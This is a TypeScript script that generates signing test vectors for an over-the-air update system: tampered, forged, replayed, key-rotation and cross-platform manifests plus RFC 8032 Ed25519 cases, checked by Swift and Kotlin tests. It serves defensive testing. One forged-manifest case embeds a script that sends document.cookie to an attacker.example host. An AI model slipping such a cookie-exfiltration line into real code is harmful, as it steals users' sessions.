// Writes signing.json: OTA integrity vectors (compiler/ota-signing.ts) that the Swift (ios/Tests/OTA) and Kotlin
// (android/tests/kotlin/OTATests.kt) tests run against their NNOTASigning, and ota-signing.test.ts checks is current.
// Deterministic: fixed test keys (never used for anything else), fixed seqs, Ed25519 signatures are deterministic.
// Usage: node src/compiler/test-fixtures/ota/make-signing-vectors.ts [--check]
import crypto from 'node:crypto';
import fs from 'node:fs';
import path from 'node:path';
import { fileURLToPath } from 'node:url';
import { parsePrivateKey, signManifest, type SigningKey } from '../../ota-signing.ts';

const here = path.dirname(fileURLToPath(import.meta.url));
const OUT = path.join(here, 'signing.json');

/** A test key from a fixed seed. */
const testKey = (label: string): SigningKey => parsePrivateKey(Buffer.concat([Buffer.from('302e020100300506032b657004220420', 'hex'),
  crypto.createHash('sha256').update(`next-native ota test key ${label}`).digest()]).toString('base64'));
const A = testKey('A'), B = testKey('B'), C = testKey('C (an attacker)');
const sha = (s: string) => crypto.createHash('sha256').update(s).digest('hex');

export function signingVectors(): unknown {
  const blob = (text: string, ext: string) => `${sha(text)}.${ext}`;
  const files = (islands: string) => ({ 'styles.json': blob('{"rules":[]}', 'json'), 'module-map.json': blob('{}', 'json'), 'islands.js': blob(islands, 'js') });
  const payload = (key: string, o: { seq?: number; platform?: string; islands?: string; rollback?: boolean; files?: Record<string, string>; prerenders?: Record<string, string>; next?: string } = {}) => JSON.stringify({
    v: 2, seq: o.seq ?? 2000, ...(o.rollback ? { rollback: true } : {}), deployment: key, pinnable: true, runtime: { abi: 1, minAbi: 1 }, mode: 'release', buildId: key,
    ...(o.next ? { next: o.next } : {}),
    platform: o.platform ?? 'ios', initialRoute: '/', routes: {}, styles: 'styles.json', islands: 'islands.js', moduleMap: 'module-map.json', actions: {},
    files: o.files ?? files(o.islands ?? `/* ${key} */`), ...(o.prerenders ? { prerenders: o.prerenders } : {}) });
  const signed = signManifest(payload('dpl_b'), [A]);
  const tamperedPayload = signed.replace('"seq":2000', '"seq":2001');
  const flipped = signed.replace(/"sig":"(.)/, (_, c: string) => `"sig":"${c === 'A' ? 'B' : 'A'}`);
  // an attacker's manifest whose signature claims key A's id
  const forged = signManifest(payload('dpl_b', { islands: 'fetch("https://attacker.example/" + document.cookie)' }), [C]).replace(`"key":"${C.id}"`, `"key":"${A.id}"`);
  // a signed file with an attacker's members appended after its signature, and that signature again
  const appended = signed.slice(0, -1) + ',"islands":"x"' + signed.slice(signed.lastIndexOf(',"signature":['));
  const manifests = [
    { name: 'signed by a trusted key', file: signed, trust: ['A'], outcome: 'ok' },
    { name: 'a byte of the signed payload changed (seq)', file: tamperedPayload, trust: ['A'], outcome: 'signature' },
    { name: 'the signature changed', file: flipped, trust: ['A'], outcome: 'signature' },
    { name: "an attacker's manifest signed with their key, named as A's", file: forged, trust: ['A'], outcome: 'signature' },
    { name: 'members appended after the signature', file: appended, trust: ['A'], outcome: 'signature' },
    { name: 'unsigned, in a release build', file: payload('dpl_b'), trust: ['A'], outcome: 'unsigned' },
    { name: 'unsigned, in a debug or preview build', file: payload('dpl_b'), trust: ['A'], unsigned: true, outcome: 'ok' },
    { name: 'a release build without keys adopts nothing (signed)', file: signed, trust: [], outcome: 'signature' },
    { name: 'a release build without keys adopts nothing (unsigned)', file: payload('dpl_b'), trust: [], outcome: 'unsigned' },
    { name: 'replayed: signed before the deployment the device took', file: signManifest(payload('dpl_b', { seq: 1000 }), [A]), trust: ['A'], floor: 2000, outcome: 'older' },
    { name: 'the same seq as the floor (the deployment the device took)', file: signed, trust: ['A'], floor: 2000, outcome: 'ok' },
    { name: 'a deliberate rollback: the older deployment signed again later', file: signManifest(payload('dpl_b', { seq: 3000, rollback: true }), [A]), trust: ['A'], floor: 2000, outcome: 'ok' },
    { name: 'a preview build ignores age', file: signManifest(payload('dpl_b', { seq: 1000 }), [A]), trust: ['A'], unsigned: true, floor: 2000, outcome: 'ok' },
    { name: 'key rotation: signed with the new key, the binary trusts both', file: signManifest(payload('dpl_b'), [B]), trust: ['A', 'B'], outcome: 'ok' },
    { name: 'key rotation: signed with the new key only, an old binary (trusts A)', file: signManifest(payload('dpl_b'), [B]), trust: ['A'], outcome: 'signature' },
    { name: 'key rotation: signed with both keys, an old binary (A)', file: signManifest(payload('dpl_b'), [A, B]), trust: ['A'], outcome: 'ok' },
    { name: 'key rotation: signed with both keys, a new binary (B)', file: signManifest(payload('dpl_b'), [A, B]), trust: ['B'], outcome: 'ok' },
    { name: 'key rotation: the old key retired (a binary that trusts B only), signed with A', file: signed, trust: ['B'], outcome: 'signature' },
    { name: "signed for Android, fetched by an iOS app", file: signManifest(payload('dpl_b', { platform: 'android' }), [A]), trust: ['A'], outcome: 'invalid' },
    { name: 'signed for iOS, fetched by an Android app', file: signed, platform: 'android', trust: ['A'], outcome: 'invalid' },
    { name: "another deployment's manifest (signed)", file: signManifest(payload('dpl_c'), [A]), trust: ['A'], outcome: 'invalid' },
    { name: 'signed, but blob names truncated to 128 bits', file: signManifest(payload('dpl_b', { files: Object.fromEntries(Object.entries(files('/* t */')).map(([k, v]) => [k, v.slice(0, 32) + v.slice(64)])) }), [A]), trust: ['A'], outcome: 'invalid' },
  ].map((c) => ({ key: 'dpl_b', platform: 'ios', unsigned: false, floor: null, ...c }));

  const text = (s: string) => s;
  const blobs = [
    { name: blob('globalThis.x = 1', 'js'), data: text('globalThis.x = 1'), matches: true },
    { name: sha('{"rules":[]}'), data: text('{"rules":[]}'), matches: true },
    { name: blob('globalThis.x = 1', 'js'), data: text('globalThis.x = 2'), matches: false },
    { name: blob('globalThis.x = 1', 'js').slice(0, 32) + '.js', data: text('globalThis.x = 1'), matches: false },
    { name: blob('globalThis.x = 1', 'js').replace('.js', 'x.js'), data: text('globalThis.x = 1'), matches: false },
  ];

  // RFC 8032 §7.1 tests 1-3 and node-signed messages, each also with a flipped bit (Kotlin's Ed25519 against both)
  const rfc = [
    { pub: 'd75a980182b10ab7d54bfed3c964073a0ee172f3daa62325af021a68f707511a', msg: '', sig: 'e5564300c360ac729086e2cc806e828a84877f1eb8e5d974d873e065224901555fb8821590a33bacc61e39701cf9b46bd25bf5f0595bbe24655141438e7a100b' },
    { pub: '3d4017c3e843895a92b70aa74d1b7ebc9c982ccf2ec4968cc0cd55f12af4660c', msg: '72', sig: '92a009a9f0d4cab8720e820b5f642540a2b27b5416503f8fb3762223ebdb69da085ac1e43e15996e458f3613d0f11d8c387b2eaeb4302aeeb00d291612bb0c00' },
    { pub: 'fc51cd8e6218a1a38da47ed00230f0580816ed13ba3303ac5deb911548908025', msg: 'af82', sig: '6291d657deec24024827e69c3abe01a30ce548a284743a445e3680d7db5ac3ac18ff9b538d16f290ae67f760984dc6594a7c15e9716ed28dc027beceea1ec40a' },
  ];
  for (const [i, k] of [A, B, C].entries()) {
    const msg = Buffer.from(`next-native ota ${i} `.repeat(i * 7 + 1));
    const raw = Buffer.from(k.publicKey, 'base64');
    rfc.push({ pub: raw.toString('hex'), msg: msg.toString('hex'), sig: crypto.sign(null, msg, k.privateKey).toString('hex') });
  }
  const ed25519 = rfc.flatMap((v) => {
    const bad = Buffer.from(v.sig, 'hex'); bad[5] ^= 1;
    const badS = Buffer.from(v.sig, 'hex'); badS[40] ^= 0x10;
    const otherMsg = v.msg + '00';
    return [{ ...v, valid: true }, { ...v, sig: bad.toString('hex'), valid: false }, { ...v, sig: badS.toString('hex'), valid: false }, { ...v, msg: otherMsg, valid: false }];
  });

  // the store's prepare against a host serving these (Swift / Kotlin tests: a stub server); the device trusts A
  const bodies: Record<string, string> = { '{"rules":[]}': 'json', '{}': 'json', '/* OLD */': 'js', '/* NEW */': 'js' };
  return {
    about: 'OTA integrity (compiler/ota-signing.ts, docs/guides/ota-signing.md): manifests: NNOTASigning.check(file, key, platform, trust (key names of `keys`), unsigned, floor) -> outcome ("ok", "unsigned", "signature", "older", "invalid"); blobs: whether a blob name (the whole sha256 + extension) matches content; ed25519: signature verification (RFC 8032 7.1 tests 1-3, node-signed, each with a flipped bit); prepare: a host serving deployments OLD (seq 1000), NEW (seq 2000), OLD signed again for a rollback (seq 3000), EVIL (signed by another key), A0 (the deployment the binary embeds, published at seq 500) and A0 signed again for a rollback (seq 4000), N66 / N659 (seq 2500, built with Next 16.6.0 / 16.5.9), for a store that trusts A and embeds A0. Generated by make-signing-vectors.ts: test keys only.',
    keys: { A: A.publicKey, B: B.publicKey, C: C.publicKey },
    keyIds: { A: A.id, B: B.id, C: C.id },
    manifests,
    blobs,
    ed25519,
    prepare: {
      trust: ['A'],
      blobs: Object.fromEntries(Object.entries(bodies).map(([body, ext]) => [`${sha(body)}.${ext}`, body])),
      manifests: {
        OLD: signManifest(payload('OLD', { seq: 1000, islands: '/* OLD */' }), [A]),
        NEW: signManifest(payload('NEW', { seq: 2000, islands: '/* NEW */' }), [A]),
        'OLD-rollback': signManifest(payload('OLD', { seq: 3000, islands: '/* OLD */', rollback: true }), [A]),
        EVIL: signManifest(payload('EVIL', { seq: 9000, islands: '/* NEW */' }), [C]),
        A0: signManifest(payload('A0', { seq: 500, islands: '/* OLD */' }), [A]),
        // (a page the app bundle has: never downloaded for the embedded deployment)
        'A0-rollback': signManifest(payload('A0', { seq: 4000, islands: '/* OLD */', rollback: true, prerenders: { '/about': blob('0:{}', 'txt') } }), [A]),
        // built with a Next minor a binary that reads 16.4 and 16.5 does not read, and with a patch of 16.5 (next.json)
        N66: signManifest(payload('N66', { seq: 2500, islands: '/* NEW */', next: '16.6.0' }), [A]),
        N659: signManifest(payload('N659', { seq: 2500, islands: '/* NEW */', next: '16.5.9' }), [A]),
      },
    },
  };
}

if (process.argv[1] === fileURLToPath(import.meta.url)) {
  const text = JSON.stringify(signingVectors(), null, 1) + '\n';
  if (process.argv.includes('--check')) {
    if (fs.readFileSync(OUT, 'utf8') !== text) { console.error(`${OUT} is not current: node ${path.relative(process.cwd(), fileURLToPath(import.meta.url))}`); process.exit(1); }
  } else fs.writeFileSync(OUT, text);
}
